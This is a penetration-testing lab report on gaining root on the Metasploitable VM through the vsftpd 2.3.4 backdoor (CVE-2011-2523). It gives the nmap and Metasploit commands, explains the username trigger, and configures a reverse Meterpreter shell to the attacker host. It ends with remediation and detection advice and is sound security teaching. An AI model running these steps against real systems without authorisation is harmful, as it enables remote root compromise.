# Exploiting CVE-2011-2523 in vsftpd 2.3.4 to Gain Root on Metasploitable

Penetration Testing Report

## Executive Summary

This engagement targeted the virtual machine Metasploitable at 192.168.217.129, with the goal of identifying and exploiting weaknesses in its exposed network services. Host discovery with a NetBIOS name scan resolved the target to the name METASPLOITABLE. Service fingerprinting identified an open FTP service on port 21 running vsftpd 2.3.4, the release whose distributed archive contained a deliberately inserted backdoor, tracked as CVE-2011-2523. The backdoor was exploited with the Metasploit module `exploit/unix/ftp/vsftpd_234_backdoor`, which returned an unauthenticated Meterpreter session running in the context of the root user. No privilege escalation step was required, because the FTP daemon runs as root and the backdoor shell inherits that context. No credentials or user interaction were required at any stage of the attack.

## Scope and Target Information

| Item | Detail |
| --- | --- |
| Target | Metasploitable — 192.168.217.129 |
| Attacker machine | Kali Linux — 192.168.217.128 |
| Service in scope | FTP (TCP 21), including the backdoor listener on TCP 6200 |
| Testing type | Black-box, unauthenticated network penetration test |
| Out of scope | All other hosts and services on the target; denial-of-service testing |
| Objective | Identify the FTP service version and gain access to the host |

## Reconnaissance & Port Scanning

Host discovery was performed with:

```
nbtscan 192.168.217.0/24
```

nbtscan sends a NetBIOS status query to every address in the range and prints the name each host answers with. This identified 192.168.217.129 as METASPLOITABLE. The MAC address column reported all zeros, which is common for a virtual network interface that does not answer the underlying address query. The last row of the output, for the broadcast address 192.168.217.255, returned `Sendto failed: Permission denied`; the broadcast address is not a host, so the error does not affect the result.

![Figure 1](images/01.jpg)

*Figure 1*

A targeted scan of port 21 was then run with version detection enabled:

```
nmap -p21 192.168.217.129 -sV
```

The `-sV` flag queries the open port for banner and version information, allowing immediate identification of the service without a full port sweep. The scan reported the host up and returned `21/tcp open ftp vsftpd 2.3.4`, with the MAC address in a VMware range and the service platform reported as Unix. The scan covered port 21 only: the scope of this engagement is the FTP service, and other services on the host were not enumerated.

![Figure 2](images/02.jpg)

*Figure 2*

## Vulnerability Identification

The reported version, vsftpd 2.3.4, is the release whose source archive was compromised in 2011. An attacker gained access to a distribution mirror and replaced the vsftpd 2.3.4 tarball with a modified copy containing a backdoor, which was served between 30 June and 3 July 2011. The backdoor was assigned CVE-2011-2523.

The modification is small. In the code that handles the FTP USER command, the injected version checks whether the supplied username ends with the two characters `:)`. If it does, the daemon forks a process that runs a shell bound to TCP port 6200 on the target, without any authentication. Anyone who can reach port 6200 then holds an interactive shell on the host.

The upstream vsftpd 2.3.4 source code is not itself vulnerable; the flaw is in the specific archive that was distributed. A host reporting this exact version therefore has to be treated as running the backdoored build until the provenance of its package is verified.

The version was then searched in Metasploit:

```
search vsftpd
```

Two modules were returned. The first, `auxiliary/dos/ftp/vsftpd_232`, is a denial-of-service module for vsftpd 2.3.2 and earlier and does not apply here. The second, `exploit/unix/ftp/vsftpd_234_backdoor`, is the backdoor command execution module, ranked excellent, with a disclosure date of 2011-07-03. It was selected by index:

```
use 1
```

![Figure 3](images/03.jpg)

*Figure 3*

## Exploitation Methodology

Within `msfconsole`, the module's options were reviewed before anything was set:

```
show options
```

RHOSTS was empty and RPORT was already 21. The module's default payload was `cmd/linux/http/x86/meterpreter_reverse_tcp` with LPORT 4444, so the session would call back to the attacker on the standard Meterpreter port, and the only value left to supply was the listening address.

![Figure 4](images/04.jpg)

*Figure 4*

The target and the listening address were then set:

```
set rhost 192.168.217.129
set lhost 192.168.217.128
```

![Figure 5](images/05.jpg)

*Figure 5*

The module was run with:

```
exploit
```

It started a handler on 192.168.217.128:4444 for the reverse payload, then ran its automatic check against the target. The check read the FTP banner and reported `220 (vsFTPd 2.3.4)`, then confirmed that the target appeared vulnerable and that the backdoor might be present. The module then sent a username ending in `:)`, which caused the target to spawn the backdoor shell on port 6200 and reported `Backdoor has been spawned!`. It connected to that shell and delivered the Meterpreter payload, which called back to the handler:

```
Meterpreter session 1 opened (192.168.217.128:4444 -> 192.168.217.129:53445)
at 2026-12-24 18:33:22 -0500
```

![Figure 6](images/06.jpg)

*Figure 6*

No privilege escalation step followed, and none was needed. The FTP daemon is started by init as root, because it has to bind the privileged port 21 before it drops to the ftp account for authenticated sessions. The backdoor code runs inside that root process, so the shell it spawns on port 6200 is a root shell from the moment it is created.

## Proof of Access

The session's working directory and the contents of the root home directory were checked:

```
pwd
cd /root
ls
```

The session started in `/`, changed into `/root` and listed it, returning the root user's own files: `.bash_history`, `.ssh`, `.vnc`, `.Xauthority`, `.mozilla`, `Desktop`, `reset_logs.sh` and `vnc.log`, among others. `/root` is mode 0700 and readable only by root, so entering it and listing its contents shows the session had root-level access to the host.

![Figure 7](images/07.jpg)

*Figure 7*

The privilege level was then read from the session itself. `getuid` asks the session which user it is running as, and Meterpreter answered `Server username: root`, so the session is running as the root account on the host:

![Figure 8](images/08.png)

*Figure 8*

## Findings & Recommendations

| Finding | Severity | Details |
| --- | --- | --- |
| Backdoor command execution in vsftpd 2.3.4 (CVE-2011-2523) — remote root shell on port 6200 | Critical (CVSS v2 base score 10.0 — unauthenticated, network-exploitable, full system compromise) | Triggered by a username ending in `:)`; the spawned shell runs as root because the daemon runs as root |
| Obsolete FTP daemon (vsftpd 2.3.4) exposed on 21/TCP | High | 2011 release, no longer maintained; FTP carries credentials and file contents in cleartext |

Recommendations:

1. Replace the vsftpd 2.3.4 installation with a current supported release (3.0.x or later), installed from a trusted source and verified against its package signature or published checksum; treat the installed binary as untrusted until it is rebuilt from verified source.
2. Retire FTP in favour of SFTP or FTPS. If FTP has to stay, limit it to the accounts that need it and disable anonymous access.
3. Restrict FTP exposure (TCP 21) to trusted internal network segments via host-based or perimeter firewall rules, and block 6200/TCP as well, since the backdoor listens there.
4. Extend the patch management process to cover end-of-life services, and monitor for the indicators of this backdoor: an unexpected listener on 6200/TCP and FTP usernames ending in `:)` in the service log.
5. After remediation, re-scan the host to confirm the installed vsftpd version and that ports 21 and 6200 are closed.

## Conclusion

This engagement achieved full root compromise of Metasploitable by exploiting CVE-2011-2523, a backdoor deliberately inserted into the distributed vsftpd 2.3.4 archive in 2011. The vulnerability required no authentication and no privilege escalation, because the backdoor hands the attacker a shell that already runs as root. The finding shows the risk of running out-of-date network services without verifying where the package came from, and how quickly a single unpatched FTP daemon turns into full control of the host.
